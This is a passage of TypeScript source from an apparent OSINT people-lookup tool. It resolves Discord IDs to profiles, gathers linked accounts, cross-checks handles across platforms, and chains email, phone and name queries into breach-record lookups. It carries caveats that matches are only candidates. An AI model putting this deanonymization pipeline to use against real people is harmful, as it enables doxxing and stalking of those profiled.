// Share in-flight reads only; failures and empty profiles are not persisted.
const discordProfileReads = new Map<string, Promise<any>>();
function extendedDiscordProfile(id: string): Promise<any> {
  const existing = discordProfileReads.get(id);
  if (existing) return existing;
  const task = (async () => {
    for (let attempt = 0; attempt < 2; attempt++) {
      let res: Response;
      try {
        res = await fetch(`https://dcdn.dstn.to/profile/${id}`, { cache: "no-store", credentials: "omit", signal: AbortSignal.timeout(10000) });
      } catch (error) {
        if (attempt === 1) throw error;
        await new Promise(resolve => setTimeout(resolve, 750));
        continue;
      }
      // Respect rate limits and permanent denials; retry only transient failures.
      if (res.status >= 500 && attempt === 0) {
        await new Promise(resolve => setTimeout(resolve, 750));
        continue;
      }
      if (!res.ok) throw new Error(`Dustin profile API HTTP ${res.status}`);
      const value = await res.json();
      if (!value || typeof value !== "object" || Array.isArray(value) || value.error || value.message ||
          (value.user?.id && String(value.user.id) !== id) || (!value.user && !Array.isArray(value.connected_accounts))) throw new Error("Invalid extended profile response");
      return value;
    }
    throw new Error("Extended profile unavailable");
  })();
  discordProfileReads.set(id, task);
  void task.finally(() => discordProfileReads.delete(id)).catch(() => {});
  return task;
}

/* ---------------------- possible identity (same-handle recon) ---------------------- */

/** Same-handle checks behind the Possible identity card. Each entry is a
 *  platform label and a builder that resolves the shared handle to a result. */
const IDENTITY_CHECKS: Array<[string, (q: string) => Promise<ModuleResult>]> = [
  ["GitHub", (q) => githubMod(q)()],
  ["GitLab", (q) => gitlabMod(q)()],
  ["Reddit", (q) => redditMod(q)()],
  ["Bluesky", (q) => blueskyMod(q)()],
  ["TikTok", (q) => tiktokLiveMod(q)()],
  ["Roblox", (q) => robloxLookup(q)],
  ["Keybase", (q) => keybaseMod(q)()],
  ["Twitch", (q) => twitchMod(q)()],
  ["YouTube", (q) => youtubeChannelMod(q)()],
];

/** Display name plus condensed stats (followers, likes, created …) for one hit. */
function identitySummary(result: ModuleResult, handle: string): { name: string; stats: string } {
  const nameRow = result.rows.find((row) => /^name$/i.test(row.k))
    ?? result.rows.find((row) => /^(?:nickname|display|channel|login)$/i.test(row.k));
  const stats = result.rows
    .filter((row) => /^(?:followers.*|hearts|likes|subscribers|karma|posts|videos|created|linked proofs|repos.*)$/i.test(row.k))
    .slice(0, 3)
    .map((row) => `${row.k} ${row.v}`)
    .join(" · ");
  return { name: nameRow ? String(nameRow.v) : `@${handle}`, stats };
}

/** Possible identity: the profile's handle checked across public platforms and
 *  aggregated into one candidate card, mixed into the Discord plan next to the
 *  breach module. Candidate evidence only — a matching handle is not a proof. */
async function possibleIdentity(handleRaw: string): Promise<ModuleResult> {
  const handle = handleRaw.trim().replace(/#.*$/, "").slice(0, 64);
  const base = { id: uid(), title: "Possible identity", source: "public sources" };
  if (!handle) {
    return {
      ...base, status: "warn",
      rows: [{ k: "status", v: "skipped — Discord profile handle unavailable" }],
      note: "The Discord profile lookup returned no username, so no same-handle platforms were checked.",
    };
  }
  const settled = await Promise.allSettled(
    IDENTITY_CHECKS.map(async ([platform, build]) => ({ platform, result: await build(handle) })),
  );
  const hits = settled
    .filter((entry): entry is PromiseFulfilledResult<{ platform: string; result: ModuleResult }> => entry.status === "fulfilled")
    .map((entry) => entry.value)
    .filter((entry) => entry.result.status === "ok");
  if (!hits.length) {
    return {
      ...base, status: "warn",
      rows: [
        { k: "handle", v: `@${handle}`, mono: true },
        { k: "candidates", v: `none found on ${IDENTITY_CHECKS.length} checked platforms` },
      ],
      note: "No public profile matched this handle on the checked platforms. Candidate evidence only — absence here is not proof of absence elsewhere.",
    };
  }
  const rows: Row[] = [{ k: "handle", v: `@${handle}`, mono: true }];
  for (const { platform, result } of hits) {
    const { name, stats } = identitySummary(result, handle);
    rows.push({ k: platform, v: stats ? `${name} — ${stats}` : name });
  }
  return {
    ...base, status: "ok", conf: 84, rows,
    accounts: hits.map(({ platform, result }) => {
      const { name } = identitySummary(result, handle);
      const url = result.links?.find((link) => /profile|channel|open/i.test(link.label))?.url ?? result.links?.[0]?.url;
      return { platform, name, url };
    }),
    images: hits.flatMap(({ platform, result }) =>
      (result.images ?? []).filter((img) => /avatar|headshot/i.test(img.label)).map((img) => ({ label: `${platform} avatar`, url: img.url }))).slice(0, 9),
    links: hits.flatMap(({ result }) => result.links ?? []).slice(0, 14),
    tags: [`${hits.length} candidates`, `${IDENTITY_CHECKS.length} platforms checked`],
    note: `Same handle as @${handle} across public platforms. Candidate evidence only — a matching handle alone does not prove these accounts belong to one person; verify each profile independently.`,
  };
}

function discordProfileMod(rawId: string, trace?: { handle: string | null }): Mod {
  return async () => {
    const id = extractDiscordId(rawId);
    if (!id) {
      return {
        id: uid(), title: "Discord profile", source: "offline", status: "err",
        rows: [{ k: "status", v: "invalid Discord ID — no lookup performed" }],
      };
    }
    try {
      const [base, extended] = await Promise.allSettled([
        jfetch(`https://japi.rest/discord/v1/user/${id}`, undefined, 8000),
        extendedDiscordProfile(id),
      ]);
      const ext = extended.status === "fulfilled" ? extended.value : null;
      const original = base.status === "fulfilled" ? base.value?.data : null;
      const d = { ...(original ?? {}), ...(ext?.user ?? {}) };
      if (!d?.username) throw new Error(d?.message ?? "unknown user");
      /* the resolved handle feeds same-handle recon (Possible identity, dorks) */
      if (trace) trace.handle = String(d.username).replace(/#.*$/, "").slice(0, 64);
      const sf = snowflakeRows(id);
      const disc = d.discriminator && d.discriminator !== "0" ? `#${d.discriminator}` : "";
      const badges = discordBadgeLabels(ext, original);
      const rows: Row[] = [
        { k: "username", v: d.username + disc, mono: true },
        { k: "display name", v: d.global_name ?? d.username },
        { k: "account type", v: d.bot ? "Bot / application" : "User account" },
        { k: "Discord ID", v: id, mono: true },
        { k: "created (UTC)", v: sf ? sf[0].v : "—", mono: true },
        ...(sf ? sf.filter(row => row.k === "account age") : []),
        { k: "badges", v: badges.length ? badges.join(" · ") : "No badges returned by sources" },
        { k: "public flags", v: String(d.public_flags ?? 0), mono: true },
      ];
      if (typeof ext?.user_profile?.bio === "string" && ext.user_profile.bio.trim()) rows.push({ k: "bio", v: ext.user_profile.bio.slice(0, 1000) });
      if (typeof ext?.user_profile?.pronouns === "string" && ext.user_profile.pronouns) rows.push({ k: "pronouns", v: ext.user_profile.pronouns.slice(0, 100) });
      /* the guild identity tag displayed next to the name (clan / primary guild) */
      const guild = d.primary_guild?.tag ? d.primary_guild : d.clan;
      if (guild?.tag) {
        rows.push({ k: "guild tag", v: `${guild.tag}${guild.identity_enabled ? "" : "  ·  not displayed"}`, mono: true });
        if (guild.identity_guild_id) rows.push({ k: "guild id", v: String(guild.identity_guild_id), mono: true });
      }
      if (d.premium_since) rows.push({ k: "nitro", v: `since ${String(d.premium_since).slice(0, 10)}`, mono: true });
      if (d.accent_color != null) rows.push({ k: "accent color", v: "#" + Number(d.accent_color).toString(16).padStart(6, "0"), mono: true });
      const avatar = discordAvatarUrl(id, d.avatar);
      const images: Array<{ label: string; url: string }> = [{ label: "avatar", url: avatar }];
      const links: PivotLink[] = [
        { label: "Avatar PNG", url: avatar },
        { label: "discord.id", url: `https://discord.id/?prefill=${id}` },
      ];
      if (d.banner) {
        const banner = `https://cdn.discordapp.com/banners/${id}/${d.banner}.png?size=1024`;
        images.push({ label: "banner", url: banner });
        links.unshift({ label: "Banner PNG", url: banner });
        rows.push({ k: "banner", v: d.banner_color ?? "custom image on file", mono: true });
      } else {
        rows.push({ k: "banner", v: d.banner_color ? String(d.banner_color) : "none set", mono: true });
      }
      rows.push({ k: "avatar hash", v: d.avatar ?? "default", mono: true });
      return {
        id: uid(), title: "Discord profile", source: ext ? "Dustin profile API + available base profile" : "JAPI profile", status: "ok", conf: 97,
        rows, images, links,
        note: ext ? undefined : "Basic profile only: extended-profile service unavailable. Connections, bio, banner and badges may be missing; re-run to retry.",
        tags: d.bot ? ["application"] : ["live profile"],
      };
    } catch {
      return {
        id: uid(), title: "Discord profile", source: "lookup corpus", status: "warn",
        rows: [{ k: "status", v: "not in lookup corpus — account may be deleted or uncached" }],
        images: [{ label: "default avatar", url: discordAvatarUrl(id, null) }],
        links: [
          { label: "discord.id", url: `https://discord.id/?prefill=${id}` },
          { label: "DiscordLookup", url: `https://discordlookup.com/user/${id}` },
        ],
      };
    }
  };
}

/* Public rosters with open widgets — online members are listed by display name. */
/* ---- connected accounts: every platform linked to the Discord profile ---- */
const CONNECTION_LABEL: Record<string, string> = {
  battlenet: "Battle.net", ebay: "eBay", epicgames: "Epic Games", facebook: "Facebook",
  github: "GitHub", instagram: "Instagram", leagueoflegends: "League of Legends",
  paypal: "PayPal", playstation: "PlayStation", reddit: "Reddit", riotgames: "Riot Games",
  spotify: "Spotify", skype: "Skype", steam: "Steam", tiktok: "TikTok", twitch: "Twitch",
  twitter: "X / Twitter", x: "X / Twitter", xbox: "Xbox", youtube: "YouTube", domain: "Website",
  bluesky: "Bluesky", threads: "Threads", roblox: "Roblox",
};
function connectionUrl(type: string, id: string, name: string): string {
  const n = encodeURIComponent(name || id);
  switch (type) {
    case "github": return `https://github.com/${n}`;
    case "twitter": case "x": return `https://x.com/${n}`;
    case "reddit": return `https://reddit.com/user/${n}`;
    case "steam": return `https://steamcommunity.com/profiles/${id}`;
    case "spotify": return `https://open.spotify.com/user/${id}`;
    case "twitch": return `https://twitch.tv/${n}`;
    case "youtube": return `https://youtube.com/channel/${id}`;
    case "instagram": return `https://instagram.com/${n}`;
    case "tiktok": return `https://tiktok.com/@${n}`;
    case "facebook": return `https://facebook.com/${id}`;
    case "xbox": return `https://xboxgamertag.com/search/${n}`;
    case "playstation": return `https://psnprofiles.com/${n}`;
    case "leagueoflegends": case "riotgames": return `https://www.op.gg/summoners/${n}`;
    case "bluesky": return `https://bsky.app/profile/${n}`;
    case "roblox": return `https://www.roblox.com/users/${id}/profile`;
    case "domain": return /^https?:/.test(name) ? name : `https://${name}`;
    default: return "";
  }
}
/* tolerant pull of a connections array out of any response shape the lookup
   sources use: {data:[…]}, {connections:[…]}, {data:{connections:[…]}}, etc. */
export function extractConnections(j: unknown, depth = 0): any[] | null {
  if (depth > 4 || !j || typeof j !== "object") return null;
  const valid = (v: unknown): v is any[] => Array.isArray(v) && v.every(c => c && typeof c === "object" && typeof c.type === "string" && (typeof c.name === "string" || typeof c.id === "string"));
  if (Array.isArray(j)) return valid(j) ? j : null;
  const obj = j as Record<string, unknown>;
  let empty: any[] | null = null;
  // Only named connection lists and known envelope keys: activities are not links.
  for (const key of ["connections", "connected_accounts", "connectedAccounts", "accounts"]) {
    if (valid(obj[key])) {
      if (obj[key].length) return obj[key];
      empty = [];
    }
  }
  for (const key of ["data", "result", "user", "profile"]) {
    const found = extractConnections(obj[key], depth + 1);
    if (found?.length) return found;
    if (found) empty = [];
  }
  return empty;
}

/* tolerant parse of a discord.dog profile page: connections + mutual servers */
function parseDiscordDog(html: string): { connections: any[]; guilds: Array<{ name: string; url?: string }> } {
  const connections: any[] = [];
  const guilds: Array<{ name: string; url?: string }> = [];
  const linksIn = (seg: string) =>
    [...seg.matchAll(/<a[^>]+href="([^"]+)"[^>]*>([\s\S]{0,160}?)<\/a>/gi)]
      .map((m) => ({ url: m[1], text: m[2].replace(/<[^>]+>/g, "").replace(/\s+/g, " ").trim() }))
      .filter((l) => l.text && !/sign in|premium|create your|discord\.dog/i.test(l.text));
  const segAfter = (re: RegExp) => {
    const m = html.match(re);
    return m ? m[1] : null;
  };
  const connSeg = segAfter(/<h[1-6][^>]*>\s*Connections?\s*<\/h[1-6]>([\s\S]{0,8000}?)(?:<h[1-6]|<section\b|$)/i);
  if (connSeg) {
    for (const l of linksIn(connSeg)) {
      connections.push({ type: l.text.toLowerCase().replace(/[^a-z]/g, ""), name: l.text, id: l.url, verified: false, _url: l.url });
    }
  }
  const guildSeg = segAfter(/<h[1-6][^>]*>\s*(?:Mutual\s+)?(?:Servers|Guilds)\s*<\/h[1-6]>([\s\S]{0,8000}?)(?:<h[1-6]|<section\b|$)/i);
  if (guildSeg) {
    for (const l of linksIn(guildSeg)) {
      if (/discord\.com|discord\.gg|invite/i.test(l.url)) guilds.push({ name: l.text, url: l.url });
    }
  }
  return { connections, guilds };
}

function connectionsMod(rawId: string): Mod {
  return async () => {
    const id = extractDiscordId(rawId);
    if (!id) {
      return {
        id: uid(), title: "Connected accounts", source: "offline", status: "err",
        rows: [{ k: "status", v: "invalid Discord ID — no lookup performed" }],
      };
    }
    /* source chain: dedicated endpoint first, then the profile payload —
       each fetched direct and again through the relay routes */
    const urls = [
      `https://dcdn.dstn.to/profile/${id}`,
      `https://japi.rest/discord/v1/user/${id}/connections`,
      `https://japi.rest/discord/v1/user/${id}`,
    ];
    let data: any[] | null = null;
    let msg = "";
    let reachable = false;
    let guilds: Array<{ name: string; url?: string }> = [];
    let checked = 0;
    // Read fresh. Empty lists are diagnostic, not winners over populated routes.
    const hasLinks = (value: unknown) => (extractConnections(value)?.length ?? 0) > 0;
    const outcomes = await Promise.all(urls.map(async (url) => {
      let direct: any = null;
      let responded = false;
      if (url.startsWith("https://dcdn.dstn.to/")) {
        try { return { value: await extendedDiscordProfile(id), responded: true }; }
        catch { return { value: null, responded: false }; }
      }
      try {
        const res = await fetch(url, { cache: "no-store", signal: AbortSignal.timeout(8000) });
        if (res.ok) { direct = await res.json(); responded = true; }
      } catch { /* public relay fallback below */ }
      if (hasLinks(direct)) return { value: direct, responded: true };
      try {
        const value = await relayedJson(url, 8000, true, hasLinks);
        return { value, responded: true };
      } catch { return { value: direct, responded }; }
    }));
    const sourceNames = ["Dustin profile API", "JAPI connections", "JAPI profile"];
    const supplyingSources = outcomes.flatMap((outcome, i) => (extractConnections(outcome.value)?.length ?? 0) > 0 ? [sourceNames[i]] : []);
    const sourceDiagnostics = outcomes.map((outcome, i) => ({
      a: sourceNames[i],
      b: !outcome.responded ? "Unavailable / blocked / invalid response" : extractConnections(outcome.value) === null ? "No connection list in response" : `${extractConnections(outcome.value)!.length} public links returned`,
    }));
    for (const outcome of outcomes) {
      reachable ||= outcome.responded;
      const arr = extractConnections(outcome.value);
      if (arr !== null) { checked++; data = [...(data ?? []), ...arr]; }
      const error = outcome.value?.data?.error ?? outcome.value?.error ?? outcome.value?.message;
      if (typeof error === "string" && !msg) msg = error;
    }
    /* discord.dog caches public profiles — connections AND mutual servers */
    if (!data?.length) {
      try {
        const html = await relayedText(`https://discord.dog/${id}`, 8000, text => parseDiscordDog(text).connections.length > 0);
        const parsed = parseDiscordDog(html);
        if (parsed.connections.length) data = parsed.connections;
        guilds = parsed.guilds;
      } catch { /* page blocked or restructured — honest fallback below */ }
    }

    if (data && data.length) {
      data = Array.from(new Map(data.map((c: any) => [`${c.type}:${c.id || c.name}`, c])).values());
      const rows: Row[] = [];
      const links: PivotLink[] = [];
      const accounts: NonNullable<ModuleResult["accounts"]> = [];
      const tags: string[] = [`${data.length} linked account${data.length > 1 ? "s" : ""}`];
      for (const c of data) {
        const type = String(c.type ?? "link");
        const label = CONNECTION_LABEL[type] ?? type;
        const name = String(c.name ?? c.id ?? "—");
        rows.push({ k: label, v: `${name} · ${c.verified ? "provider-verified link" : "unverified link"}${c.id && c.id !== name ? ` · ID: ${c.id}` : ""}`, mono: true });
        const u = c._url ?? connectionUrl(type, String(c.id ?? ""), String(c.name ?? ""));
        if (u && /^https?:/.test(String(u))) links.push({ label, url: String(u) });
        accounts.push({ platform: label, name, ...(u && /^https?:/.test(String(u)) ? { url: String(u) } : {}) });
      }
      /* the servers this account shows up in (cached mutual guilds) */
      if (guilds.length) {
        for (const g of guilds.slice(0, 8)) {
          rows.push({ k: "server", v: g.name.slice(0, 90), mono: true });
          if (g.url && /^https?:/.test(g.url)) links.push({ label: "Server", url: g.url });
        }
        tags.push(`${guilds.length} server${guilds.length > 1 ? "s" : ""}`);
      }
      return {
        id: uid(), title: "Connected accounts", source: "public third-party sources", status: "ok",
        rows, links, accounts, tags, list: sourceDiagnostics, note: `Links supplied by: ${supplyingSources.join(", ") || "discord.dog cached page"}. Public or cached links only. Provider verification is reported by the source, not independently checked. Private connections are unavailable.`,
      };
    }
    const note = /bot/i.test(msg) ? "Source identifies an application account"
      : checked > 0 ? "No public linked accounts returned"
      : reachable ? "Lookup incomplete — sources did not supply linked accounts"
      : "Connection sources unavailable";
    return {
      id: uid(), title: "Connected accounts", source: "public third-party sources", status: "warn",
      rows: [{ k: "Result", v: note }, { k: "Coverage", v: `${checked} of ${urls.length} API endpoints returned a connection list` }],
      list: sourceDiagnostics,
      note: "Not a “no accounts” result. The source could not confirm any links, including Spotify. View the profile in Discord to check visible connections; this app cannot read private links or use your Discord session.",
      links: [
        { label: "discord.dog", url: `https://discord.dog/${id}` },
        { label: "discord.id", url: `https://discord.id/?prefill=${id}` },
        { label: "DiscordLookup", url: `https://discordlookup.com/user/${id}` },
      ],
    };
  };
}

/* ============================= orchestration ============================= */

/** Additional public-profile sources; candidates are not identity matches. */
function codebergMod(q: string): Mod {
  return async () => {
    const url = `https://codeberg.org/api/v1/users/${encodeURIComponent(q)}`;
    const res = await fetch(url, { signal: AbortSignal.timeout(8000) });
    if (res.status === 404) return { id: uid(), title: "Codeberg", source: "Codeberg API", status: "warn", rows: [{ k: "account", v: "not found" }] };
    if (!res.ok) throw new Error(`Codeberg HTTP ${res.status}`);
    const j = await res.json();
    if (typeof j.login !== "string" || j.login.toLowerCase() !== q.toLowerCase()) throw new Error("Unexpected Codeberg response");
    return {
      id: uid(), title: "Codeberg", source: "Codeberg API", status: "ok",
      rows: [{ k: "username", v: j.login }, { k: "name", v: String(j.full_name || "not published") }, { k: "created", v: String(j.created || "unknown").slice(0, 10) }],
      links: [{ label: "Public profile", url: `https://codeberg.org/${encodeURIComponent(j.login)}` }],
      note: "Exact username match only — not proof of the same person.",
    };
  };
}

function stackoverflowMod(q: string): Mod {
  return async () => {
    const url = `https://api.stackexchange.com/2.3/users?site=stackoverflow&inname=${encodeURIComponent(q)}&pagesize=10&sort=reputation&order=desc`;
    const res = await fetch(url, { signal: AbortSignal.timeout(8000) });
    if (!res.ok) throw new Error(`Stack Exchange HTTP ${res.status}`);
    const j = await res.json();
    if (!Array.isArray(j.items)) throw new Error("Unexpected Stack Exchange response");
    const matches = j.items.filter((u: any) => typeof u.display_name === "string" && u.display_name.toLowerCase() === q.toLowerCase() && Number.isSafeInteger(u.user_id)).slice(0, 5);
    return {
      id: uid(), title: "Stack Overflow", source: "Stack Exchange API", status: matches.length ? "ok" : "warn",
      rows: [{ k: "exact display-name candidates", v: String(matches.length) }],
      list: matches.map((u: any) => ({ a: u.display_name, b: `reputation: ${Number(u.reputation || 0)} · user ${u.user_id}` })),
      links: matches.map((u: any) => ({ label: `Profile ${u.user_id}`, url: `https://stackoverflow.com/users/${u.user_id}` })),
      note: "Display names are not unique; these are candidates, not verified identities. Results limited to the first 10 search hits.",
    };
  };
}

/** Conservative public IPv4 guard for additional passive infrastructure sources. */
export function isPublicLookupIPv4(ip: string): boolean {
  if (!RE_IPV4.test(ip)) return false;
  const n = ip.split(".").map(Number);
  if (n.some(v => v > 255)) return false;
  const [a, b] = n;
  return !(a === 0 || a === 10 || a === 127 || a >= 224 ||
    (a === 100 && b >= 64 && b <= 127) || (a === 169 && b === 254) ||
    (a === 172 && b >= 16 && b <= 31) || (a === 192 && (b === 0 || b === 168)) ||
    (a === 198 && (b === 18 || b === 19 || (b === 51 && n[2] === 100))) ||
    (a === 203 && b === 0 && n[2] === 113));
}
function passiveInfrastructureMod(ip: string, provider: "internetdb" | "ripe"): Mod {
  return async () => {
    const title = provider === "internetdb" ? "Observed services" : "Routing ownership";
    const source = provider === "internetdb" ? "Shodan InternetDB" : "RIPEstat RIS";
    if (!isPublicLookupIPv4(ip)) return { id: uid(), title, source: "offline", status: "warn", rows: [{ k: "Lookup skipped", v: "This source currently supports public IPv4 only" }] };
    const endpoint = provider === "internetdb" ? `https://internetdb.shodan.io/${encodeURIComponent(ip)}` : `https://stat.ripe.net/data/network-info/data.json?resource=${encodeURIComponent(ip)}`;
    const res = await fetch(endpoint, { signal: AbortSignal.timeout(8000), credentials: "omit", redirect: "error" });
    if (res.status === 404) return { id: uid(), title, source, status: "warn", rows: [{ k: "Result", v: "No record returned" }], note: "Missing records do not prove the host has no exposed services or routing." };
    if (!res.ok) throw new Error(`${source} HTTP ${res.status}`);
    const j = await res.json();
    if (provider === "ripe") {
      if (j.status !== "ok" || !j.data || !Array.isArray(j.data.asns)) throw new Error("Invalid RIPEstat response");
      const asns = j.data.asns.filter((v: unknown) => /^\d+$/.test(String(v))).map(String);
      return { id: uid(), title, source, status: j.data.prefix ? "ok" : "warn", rows: [
        { k: "IP address", v: ip }, { k: "Routed prefix", v: String(j.data.prefix || "Not announced / not returned") },
        { k: "Announcing ASNs", v: asns.map((v: string) => `AS${v}`).join(", ") || "Not returned" },
      ], links: [{ label: "RIPEstat report", url: `https://stat.ripe.net/${ip}` }], note: "Routing evidence from periodic RIS data dumps; ASN ownership does not identify a person or their exact location." };
    }
    if (j.ip !== ip || !Array.isArray(j.ports) || !Array.isArray(j.hostnames) || !Array.isArray(j.vulns)) throw new Error("Invalid InternetDB response");
    const strings = (values: unknown) => Array.isArray(values) ? values.filter((v): v is string => typeof v === "string").slice(0, 100) : [];
    const ports = j.ports.filter((v: unknown) => Number.isInteger(v) && Number(v) > 0 && Number(v) <= 65535);
    const cves = strings(j.vulns).filter(v => /^CVE-\d{4}-\d+$/i.test(v));
    return { id: uid(), title, source, status: "ok", rows: [
      { k: "Observed ports", v: ports.join(", ") || "None in snapshot" },
      { k: "Hostnames", v: strings(j.hostnames).join(", ") || "None in snapshot" },
      { k: "Software fingerprints", v: strings(j.cpes).join(", ") || "Not returned" },
      { k: "Tags", v: strings(j.tags).join(", ") || "None in snapshot" },
    ], list: cves.map(v => ({ a: v, b: "Provider-reported; requires verification" })),
    links: [{ label: "Shodan host record", url: `https://www.shodan.io/host/${ip}` }],
    note: "Passive provider snapshot, updated weekly—not a live scan. CVEs may be unverified or stale. An IP address is not proof of personal identity." };
  };
}

// Retain these existing provider adapters as dormant implementations while
// username mode is narrowed to ArchiveHunt-only. They are not scheduled or run.
void [
  githubMod, hnMod, redditMod, robloxLookup, gitlabMod, keybaseMod, chessMod,
  lichessMod, minecraftMod, steamMod, blueskyMod, twitchMod, youtubeChannelMod,
  telegramMod, linktreeMod, soundcloudMod, tiktokLiveMod, npmMod, devtoMod,
  codebergMod, stackoverflowMod,
];

/* ------------------------------ advanced email trace ------------------------------ */

/** Local part of an email, used as a candidate handle for profile traces. */
function emailHandle(email: string): string {
  return email.split("@")[0].replace(/\+.*$/, "").toLowerCase();
}

const NAME_FIELD = /^(?:name|full[\s_-]?name|display[\s_-]?name|real[\s_-]?name|legal[\s_-]?name)$/i;
const FIRST_FIELD = /^first[\s_-]?name$/i;
const LAST_FIELD = /^(?:last[\s_-]?name|surname)$/i;

function cleanNameCandidate(value: unknown): string | null {
  const text = String(value ?? "").trim().replace(/\s+/g, " ");
  if (text.length < 3 || text.length > 80 || text.includes("@") || /\d{3,}/.test(text)) return null;
  return text;
}

/** Pull a person-name candidate out of an email lookup result, profiles first. */
function nameFromEmailResult(result: ModuleResult): string | null {
  const fields = [
    ...(result.kryptoniteEvidence?.profiles.flatMap((profile) => profile.fields) ?? []),
    ...(result.kryptoniteEvidence?.groups.flatMap((group) => group.records.flatMap((record) => record.fields)) ?? []),
    ...result.rows.map((row) => ({ label: row.k, value: String(row.v ?? "") })),
  ];
  for (const field of fields) {
    if (NAME_FIELD.test(field.label)) {
      const name = cleanNameCandidate(field.value);
      if (name) return name;
    }
  }
  const first = fields.find((field) => FIRST_FIELD.test(field.label));
  const last = fields.find((field) => LAST_FIELD.test(field.label));
  if (first && last) {
    const name = cleanNameCandidate(`${first.value} ${last.value}`);
    if (name) return name;
  }
  return null;
}

/** Honest placeholder for a trace branch that has nothing legitimate to query. */
function skippedTrace(title: string, source: string, why: string): ModuleResult {
  return { id: uid(), title, source, status: "warn", rows: [{ k: "status", v: `${why} — trace skipped.` }], list: [] };
}

/** Every derived-query branch must state what the query was derived from. */
function withCandidateNote(result: ModuleResult, query: string, origin: string): ModuleResult {
  const note = `Queried with "${query}" (${origin}) — a candidate, not a confirmed identity.`;
  return { ...result, note: [result.note, note].filter(Boolean).join(" ") };
}

/** Adapters a focused platform view schedules through its `only` filter
 *  without joining the default username/accounts fan-out — requested rows
 *  only, never general lookups. */
export function planModules(q: string, type: Exclude<SelType, "auto">, opts: EngineOpts, only?: string[]): Array<{ name: string; run: Mod }> {
  const mods: Array<{ name: string; run: Mod }> = [];
  const live = (name: string, fn: Mod) => { if (opts.live) mods.push({ name, run: fn }); };
  const pivot = (name: string, make: () => ModuleResult | Promise<ModuleResult>) => { if (opts.pivots) mods.push({ name, run: async () => make() }); };

  const accountChecks = () => {
    const addAccountCheck = (name: string, run: Mod) => live(name, async () => {
      const result = await run();
      const caveat = "A result is specific to this platform; a matching handle alone does not establish that accounts belong to the same person.";
      return { ...result, note: [result.note, caveat].filter(Boolean).join(" ") };
    });
    addAccountCheck("GitHub", githubMod(q));
    addAccountCheck("GitLab", gitlabMod(q));
    addAccountCheck("Reddit", redditMod(q));
    addAccountCheck("Bluesky", blueskyMod(q));
    addAccountCheck("TikTok", tiktokLiveMod(q));
    addAccountCheck("Roblox", async () => robloxLookup(q));
    addAccountCheck("Keybase", keybaseMod(q));
  };

  switch (type) {
    case "username":
      // The auto/username path includes real profile-source checks; results
      // confirm only the specific platform account, never cross-platform identity.
      accountChecks();
      if (opts.breach !== false) {
        live("ArchiveHunt · Username", kryptoniteModuleMod(q, "username"));
        // Roblox corpus rows for the same handle — this is the breach source
        // the dedicated Roblox view surfaces next to its account check.
        live("ArchiveHunt · Roblox", kryptoniteModuleMod(q, "roblox"));
      }
      break;
    case "accounts":
      accountChecks();
      if (opts.breach !== false) {
        live("ArchiveHunt · Username", kryptoniteModuleMod(q, "username"));
      }
      break;
    case "email": {
      live("anatomy + mx", emailCoreMod(q));
      const handle = emailHandle(q);
      // Shared across branches: the name branch queries whatever name the
      // primary email response actually carried — never a guessed name.
      const trace: { name: string | null } = { name: null };
      if (opts.breach !== false) {
        live("ArchiveHunt · Email", async () => {
          const result = await kryptoniteEmailMod(q)();
          trace.name = nameFromEmailResult(result);
          return result;
        });
        // Possibility profiles: the social fan-out probes the derived handle
        // across the vendor's platforms (Facebook, TikTok, Instagram, …).
        live("ArchiveHunt · Profiles", async () => {
          if (handle.length < 3) return skippedTrace("ArchiveHunt · Profiles", "ArchiveHunt", `handle "${handle}" is too short to probe`);
          const result = await kryptoniteModuleMod(handle, "social", "Profiles")();
          return withCandidateNote(result, handle, "derived from the email local part");
        });
        // Name: chained on the name found in the email response, skipped honestly otherwise.
        live("ArchiveHunt · Name", async () => {
          if (!trace.name) return skippedTrace("ArchiveHunt · Name", "ArchiveHunt", "no name field in the returned email records");
          const result = await kryptoniteModuleMod(trace.name, "name")();
          return withCandidateNote(result, trace.name, "found in the email response");
        });
      }
      // Derived-handle platform probe — a live public source, not a breach source.
      live("TikTok · derived", async () => {
        if (handle.length < 3) return skippedTrace("TikTok · derived", "relay", `handle "${handle}" is too short to probe`);
        const result = await tiktokLiveMod(handle)();
        return withCandidateNote(result, handle, "derived from the email local part");
      });
      live("emailrep", emailrepMod(q));
      live("gravatar", gravatarMod(q));
      pivot("exposure pivots", () => emailPivotMod(q));
      pivot("dorks", () => dorkModule(q, "email"));
      if (opts.index) mods.push({ name: "handle sweep", run: async () => sweepModule(q.split("@")[0]) });
      break;
    }
    case "phone":
      live("number intel", phoneIntelMod(q));
      if (opts.breach !== false) live("ArchiveHunt · Phone", kryptoniteModuleMod(q, "phone"));
      pivot("exposure pivots", () => phonePivotMod(q));
      pivot("dorks", () => dorkModule(q, "phone"));
      break;
    case "name":
      // Full-name identity lookup: the name corpus plus the social fan-out
      // probe (Facebook, Instagram, TikTok, …), then site-targeted dorks.
      if (opts.breach !== false) {
        live("ArchiveHunt · Name", kryptoniteModuleMod(q, "name"));
        live("ArchiveHunt · Profiles", kryptoniteModuleMod(q, "social", "Profiles"));
      }
      pivot("dorks", () => dorkModule(q, "name"));
      break;
    case "ip":
      live("geo / asn", ipGeoMod(q));
      live("observed services", passiveInfrastructureMod(q, "internetdb"));
      live("routing ownership", passiveInfrastructureMod(q, "ripe"));
      live("reverse dns", ipPtrMod(q));
      live("reverse ip", revIpMod(q));
      if (opts.breach !== false) live("ArchiveHunt · IP", kryptoniteModuleMod(q, "ip"));
      pivot("reputation", () => repPivotMod(q, "ip"));
      pivot("dorks", () => dorkModule(q, "ip"));
      break;
    case "domain":
      live("rdap", rdapMod(q));
      live("dns", dnsMod(q));
      live("certificates", certMod(q));
      live("wayback", waybackMod(q));
      if (opts.breach !== false) live("ArchiveHunt · Domain", kryptoniteModuleMod(q, "domain"));
      pivot("reputation", () => repPivotMod(q, "domain"));
      pivot("dorks", () => dorkModule(q, "domain"));
      break;
    case "discord": {
      /* Prioritize the ID-keyed ArchiveHunt lookup immediately after the
         profile so slower identity and connection pivots cannot leave the
         requested Discord corpus source queued at the end of the run. */
      const trace: { handle: string | null; robloxHandle: string | null } = { handle: null, robloxHandle: null };
      mods.push({ name: "snowflake", run: snowflakeMod(q) });
      live("discord profile", discordProfileMod(q, trace));
      if (opts.breach !== false) live("ArchiveHunt · Discord", kryptoniteModuleMod(q, "discord"));
      live("Possible identity", async () => possibleIdentity(trace.handle ?? ""));
      pivot("dorks", async () => (trace.handle
        ? dorkModule(trace.handle, "username")
        : {
          id: uid(), title: "dorks", source: "engine", status: "warn",
          rows: [{ k: "status", v: "skipped — Discord profile handle unavailable" }],
        }));
      live("connected accounts", async () => {
        const result = await connectionsMod(q)();
